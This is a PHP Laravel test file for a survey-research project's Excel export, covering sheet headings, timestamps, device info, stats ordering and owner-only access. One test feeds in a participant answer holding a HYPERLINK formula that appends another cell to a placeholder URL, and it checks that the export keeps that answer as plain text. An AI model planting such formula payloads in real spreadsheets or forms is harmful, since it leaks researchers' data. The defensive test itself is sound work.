<?php

namespace Tests\Feature;

use App\Exports\Mart\MartProjectExport;
use App\Mart\MartAnswer;
use App\Mart\MartDeviceInfo;
use App\Mart\MartEntry;
use App\Mart\MartProject;
use App\Mart\MartQuestion;
use App\Mart\MartSchedule;
use App\Mart\MartStat;
use App\User;
use Maatwebsite\Excel\Facades\Excel;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use Tests\TestCase;

class MartExportTest extends TestCase
{
    protected MartProject $martProject;

    protected MartSchedule $schedule;

    protected function setUp(): void
    {
        parent::setUp();

        // Make project a MART project
        $this->project->update([
            'inputs' => json_encode([
                ['type' => 'mart', 'projectOptions' => [
                    'startDateAndTime' => ['date' => '2025-01-01', 'time' => '00:00'],
                    'endDateAndTime' => ['date' => '2025-12-31', 'time' => '23:59'],
                ]],
            ]),
        ]);

        // Create MART project record
        $this->martProject = MartProject::firstOrCreate([
            'main_project_id' => $this->project->id,
        ]);

        // Create a schedule with questions
        $this->schedule = MartSchedule::create([
            'mart_project_id' => $this->martProject->id,
            'questionnaire_id' => 1,
            'name' => 'Daily Survey',
            'type' => 'repeating',
            'timing_config' => [],
            'notification_config' => [],
        ]);
    }

    protected function tearDown(): void
    {
        // Clean up MART database records (not wrapped in transaction)
        MartAnswer::whereIn('entry_id',
            MartEntry::where('schedule_id', $this->schedule->id)->pluck('id')
        )->delete();
        MartEntry::where('schedule_id', $this->schedule->id)->delete();
        MartQuestion::where('schedule_id', $this->schedule->id)->delete();
        MartStat::where('mart_project_id', $this->martProject->id)->delete();
        MartDeviceInfo::where('participant_id', 'TEST_PARTICIPANT')->delete();
        $this->schedule->delete();

        parent::tearDown();
    }

    /** @test */
    public function it_exports_mart_project_as_xlsx()
    {
        Excel::fake();

        $this->actingAs($this->user)
            ->get("/projects/{$this->project->id}/export")
            ->assertOk();

        Excel::assertDownloaded('mart_project_' . $this->project->id . '_data_all.xlsx');
    }

    /** @test */
    public function it_exports_with_questionnaire_data()
    {
        // Create questions
        $q1 = MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'How are you feeling?',
            'type' => 'range',
            'config' => ['min' => 1, 'max' => 10],
            'is_mandatory' => true,
            'version' => 1,
        ]);

        $q2 = MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 2,
            'text' => 'What did you do today?',
            'type' => 'multiple choice',
            'config' => ['options' => ['Work', 'Exercise', 'Rest']],
            'is_mandatory' => false,
            'version' => 1,
        ]);

        // Create an entry with answers
        $entry = MartEntry::create([
            'schedule_id' => $this->schedule->id,
            'questionnaire_id' => 1,
            'main_entry_id' => 0,
            'participant_id' => 'TEST_PARTICIPANT',
            'started_at' => now()->subMinutes(5),
            'completed_at' => now(),
            'duration_ms' => 300000,
            'timezone' => 'Europe/Berlin',
            'timestamp' => now()->timestamp,
        ]);

        MartAnswer::create([
            'entry_id' => $entry->id,
            'question_uuid' => $q1->uuid,
            'question_version' => 1,
            'answer_value' => '7',
        ]);

        MartAnswer::create([
            'entry_id' => $entry->id,
            'question_uuid' => $q2->uuid,
            'question_version' => 1,
            'answer_value' => json_encode(['Work', 'Exercise']),
        ]);

        $export = new MartProjectExport($this->project);
        $sheets = $export->sheets();

        $this->assertCount(5, $sheets, 'Export should have 5 sheets');

        // Test entries sheet
        $entriesSheet = $sheets[0];
        $headings = $entriesSheet->headings();

        $this->assertContains('How are you feeling?', $headings);
        $this->assertContains('What did you do today?', $headings);

        $collection = $entriesSheet->collection();
        $this->assertCount(1, $collection);

        $row = $entriesSheet->map($collection->first());
        $this->assertEquals('TEST_PARTICIPANT', $row[0]);
        $this->assertEquals('7', $row[9]); // First question answer
        $this->assertEquals('Work, Exercise', $row[10]); // Multiple choice joined
    }

    /** @test */
    public function a_typed_answer_starting_with_an_equals_sign_stays_text_in_the_file()
    {
        // A participant could type a formula, e.g. a HYPERLINK that sends
        // other cells away when the researcher clicks it.
        $question = MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'Describe today in one word.',
            'type' => 'text',
            'config' => [],
            'is_mandatory' => true,
            'version' => 1,
        ]);
        $entry = MartEntry::create([
            'schedule_id' => $this->schedule->id,
            'questionnaire_id' => 1,
            'main_entry_id' => 0,
            'participant_id' => 'TEST_PARTICIPANT',
            'started_at' => now()->subMinutes(5),
            'completed_at' => now(),
            'duration_ms' => 300000,
            'timezone' => 'Europe/Berlin',
            'timestamp' => now()->timestamp,
        ]);
        MartAnswer::create([
            'entry_id' => $entry->id,
            'question_uuid' => $question->uuid,
            'question_version' => 1,
            'answer_value' => json_encode(['=HYPERLINK("https://example.test/?"&A2,"Open")']),
        ]);

        $answerCell = $this->exportedWorkbook()->getSheetByName('Questionnaire answers')->getCell('J2');

        $this->assertSame(DataType::TYPE_STRING, $answerCell->getDataType());
    }

    /** @test */
    public function an_answer_number_stays_a_number_in_the_file()
    {
        $question = MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'Hours of sleep',
            'type' => 'number',
            'config' => [],
            'is_mandatory' => true,
            'version' => 1,
        ]);
        $entry = MartEntry::create([
            'schedule_id' => $this->schedule->id,
            'questionnaire_id' => 1,
            'main_entry_id' => 0,
            'participant_id' => 'TEST_PARTICIPANT',
            'started_at' => now()->subMinutes(5),
            'completed_at' => now(),
            'duration_ms' => 300000,
            'timezone' => 'Europe/Berlin',
            'timestamp' => now()->timestamp,
        ]);
        MartAnswer::create([
            'entry_id' => $entry->id,
            'question_uuid' => $question->uuid,
            'question_version' => 1,
            'answer_value' => json_encode([7]),
        ]);

        $answerCell = $this->exportedWorkbook()->getSheetByName('Questionnaire answers')->getCell('J2');

        $this->assertSame(DataType::TYPE_NUMERIC, $answerCell->getDataType());
    }

    /** The export as the researcher's spreadsheet program reads it. */
    private function exportedWorkbook(): Spreadsheet
    {
        $path = tempnam(sys_get_temp_dir(), 'mart-export') . '.xlsx';
        file_put_contents($path, Excel::raw(new MartProjectExport($this->project), \Maatwebsite\Excel\Excel::XLSX));

        try {
            return IOFactory::load($path);
        } finally {
            unlink($path);
        }
    }

    /** @test */
    public function it_exports_device_info()
    {
        MartDeviceInfo::create([
            'case_id' => $this->case->id,
            'participant_id' => 'TEST_PARTICIPANT',
            'os' => 'android',
            'os_version' => '14',
            'model' => 'Pixel 8',
            'manufacturer' => 'Google',
            'detected_at' => now(),
        ]);

        $export = new MartProjectExport($this->project);
        $deviceSheet = $export->sheets()[1];

        $collection = $deviceSheet->collection();
        $this->assertCount(1, $collection);

        $row = $deviceSheet->map($collection->first());
        $this->assertEquals('TEST_PARTICIPANT', $row[0]);
        $this->assertEquals('android', $row[1]);
        $this->assertEquals('Pixel 8', $row[3]);
    }

    /** @test */
    public function it_exports_stats()
    {
        MartStat::create([
            'mart_project_id' => $this->martProject->id,
            'participant_id' => 'TEST_PARTICIPANT',
            'timestamp' => 1776767220123,
            'timezone' => 'Europe/Berlin',
        ]);

        $export = new MartProjectExport($this->project);
        $statsSheet = $export->sheets()[2];

        $collection = $statsSheet->collection();
        $this->assertCount(1, $collection);

        $row = array_combine($statsSheet->headings(), $statsSheet->map($collection->first()));
        $this->assertEquals('TEST_PARTICIPANT', $row['participant_id']);
        $this->assertEquals(1776767220123, $row['collected_at_ts']);
    }

    /** @test */
    public function it_skips_display_questions_in_headings()
    {
        MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'Welcome to the survey',
            'type' => 'display',
            'config' => [],
            'is_mandatory' => false,
            'version' => 1,
        ]);

        MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 2,
            'text' => 'Rate your mood',
            'type' => 'range',
            'config' => ['min' => 1, 'max' => 5],
            'is_mandatory' => true,
            'version' => 1,
        ]);

        $export = new MartProjectExport($this->project);
        $entriesSheet = $export->sheets()[0];
        $headings = $entriesSheet->headings();

        $this->assertNotContains('Welcome to the survey', $headings);
        $this->assertContains('Rate your mood', $headings);
    }

    /** @test */
    public function it_heads_a_column_with_the_item_text_without_html()
    {
        MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'Text input<br> Describe your <b>day</b>.',
            'type' => 'text',
            'config' => [],
            'is_mandatory' => true,
            'version' => 1,
        ]);

        $headings = (new MartProjectExport($this->project))->sheets()[0]->headings();

        $this->assertContains('Text input Describe your day.', $headings);
    }

    /** @test */
    public function it_gives_a_display_item_with_answer_options_no_column()
    {
        // The app greys the options out and never sends an answer for them.
        MartQuestion::create([
            'schedule_id' => $this->schedule->id,
            'position' => 1,
            'text' => 'Options shown disabled',
            'type' => 'display',
            'config' => ['displaySelection' => 'checkbox', 'options' => ['Option 1', 'Option 2']],
            'is_mandatory' => false,
            'version' => 1,
        ]);

        $headings = (new MartProjectExport($this->project))->sheets()[0]->headings();

        $this->assertNotContains('Options shown disabled', $headings);
    }

    /** @test */
    public function it_denies_export_to_non_owner()
    {
        $otherUser = User::factory()->researcher()->create();

        $this->actingAs($otherUser)
            ->get("/projects/{$this->project->id}/export")
            ->assertStatus(403);
    }

    /** @test */
    public function regular_project_export_still_works()
    {
        // Reset to non-MART project
        $this->project->update(['inputs' => '[]']);

        Excel::fake();

        $this->actingAs($this->user)
            ->get("/projects/{$this->project->id}/export")
            ->assertOk();

        Excel::assertDownloaded('cases from ' . $this->project->name . ' project.xlsx');
    }

    /** @test */
    public function the_project_export_is_named_after_the_project_id()
    {
        Excel::fake();

        $this->actingAs($this->user)->get("/projects/{$this->project->id}/export")->assertOk();

        Excel::assertDownloaded('mart_project_' . $this->project->id . '_data_all.xlsx');
    }

    /** @test */
    public function a_participant_export_is_named_after_the_participant_id()
    {
        $this->case->update(['name' => 'PA808A6']);
        Excel::fake();

        $this->actingAs($this->user)->get("/cases/{$this->case->id}/export")->assertOk();

        Excel::assertDownloaded('mart_project_' . $this->project->id . '_data_PA808A6.xlsx');
    }

    /** @test */
    public function the_stats_sheet_names_its_android_columns()
    {
        $headings = (new MartProjectExport($this->project))->sheets()[2]->headings();

        $this->assertSame(['participant_id', 'collected_at_datetime', 'collected_at_ts', 'timezone', 'android_app_usage_summary', 'android_event_logs'], $headings);
    }

    /** @test */
    public function answers_have_the_apps_start_time_in_milliseconds()
    {
        $row = $this->answerRow(['started_at_ms' => 1796380000123, 'duration_ms' => 300000]);

        $this->assertSame(1796380000123, $row['started_at_ts']);
    }

    /** @test */
    public function answers_have_the_completion_time_in_milliseconds()
    {
        $row = $this->answerRow(['started_at_ms' => 1796380000123, 'duration_ms' => 300000]);

        $this->assertSame(1796380300123, $row['completed_at_ts']);
    }

    /** @test */
    public function older_answers_take_the_milliseconds_from_the_stored_start()
    {
        $row = $this->answerRow(['started_at' => '2026-12-04 10:00:00']);

        $this->assertSame(\Illuminate\Support\Carbon::parse('2026-12-04 10:00:00')->getTimestampMs(), $row['started_at_ts']);
    }

    /**
     * @return array<string, mixed> the entry's export row, keyed by heading
     */
    private function answerRow(array $fields): array
    {
        MartEntry::create([
            'schedule_id' => $this->schedule->id,
            'questionnaire_id' => 1,
            'main_entry_id' => 0,
            'participant_id' => 'TEST_PARTICIPANT',
            'started_at' => now()->subMinutes(5),
            'completed_at' => now(),
            'duration_ms' => 300000,
            'timezone' => 'Europe/Berlin',
            'timestamp' => now()->timestamp,
            ...$fields,
        ]);
        $sheet = (new MartProjectExport($this->project))->sheets()[0];
        $headings = $sheet->headings();

        return array_combine($headings, array_slice($sheet->map($sheet->collection()->first()), 0, count($headings)));
    }

    /**
     * Android stats rows run to megabytes of event data, and MySQL refuses to
     * sort rows that outgrow its sort buffer ("Out of sort memory").
     *
     * @test
     */
    public function stats_with_megabytes_of_events_still_export()
    {
        $stat = MartStat::create([
            'mart_project_id' => $this->martProject->id,
            'participant_id' => 'TEST_PARTICIPANT',
            'android_event_stats' => array_fill(0, 30000, ['packageName' => 'com.example.app', 'eventType' => 1, 'timeStamp' => 1700000000000]),
            'timestamp' => 1776767220,
            'timezone' => 'Europe/Berlin',
        ]);

        try {
            $file = Excel::raw(new MartProjectExport($this->project), \Maatwebsite\Excel\Excel::XLSX);

            $this->assertNotEmpty($file);
        } finally {
            $stat->delete();
        }
    }

    /** @test */
    public function stats_are_ordered_by_participant_then_time()
    {
        foreach ([['B', 2], ['A', 3], ['A', 1]] as [$participant, $timestamp]) {
            MartStat::create(['mart_project_id' => $this->martProject->id, 'participant_id' => $participant, 'timestamp' => $timestamp, 'timezone' => 'Europe/Berlin']);
        }

        $rows = (new MartProjectExport($this->project))->sheets()[2]->collection()
            ->map(fn ($stat) => $stat->participant_id . $stat->timestamp)->all();

        $this->assertSame(['A1', 'A3', 'B2'], $rows);
    }

    /** @test */
    public function stats_have_the_collection_time_as_a_date()
    {
        $sheet = (new MartProjectExport($this->project))->sheets()[2];
        $stat = new MartStat(['participant_id' => 'A', 'timestamp' => 1796380000123, 'timezone' => 'Europe/Berlin']);
        $row = array_combine($sheet->headings(), $sheet->map($stat));

        $this->assertSame(
            \Illuminate\Support\Carbon::createFromTimestampMs(1796380000123)->setTimezone(config('app.timezone'))->toDateTimeString(),
            $row['collected_at_datetime'],
        );
    }

    /** @test */
    public function the_entries_sheet_names_date_columns_datetime_and_ts()
    {
        $headings = (new MartProjectExport($this->project))->sheets()[0]->headings();

        $this->assertSame(
            ['started_at_datetime', 'started_at_ts', 'completed_at_datetime', 'completed_at_ts'],
            array_slice($headings, 3, 4),
        );
    }
}
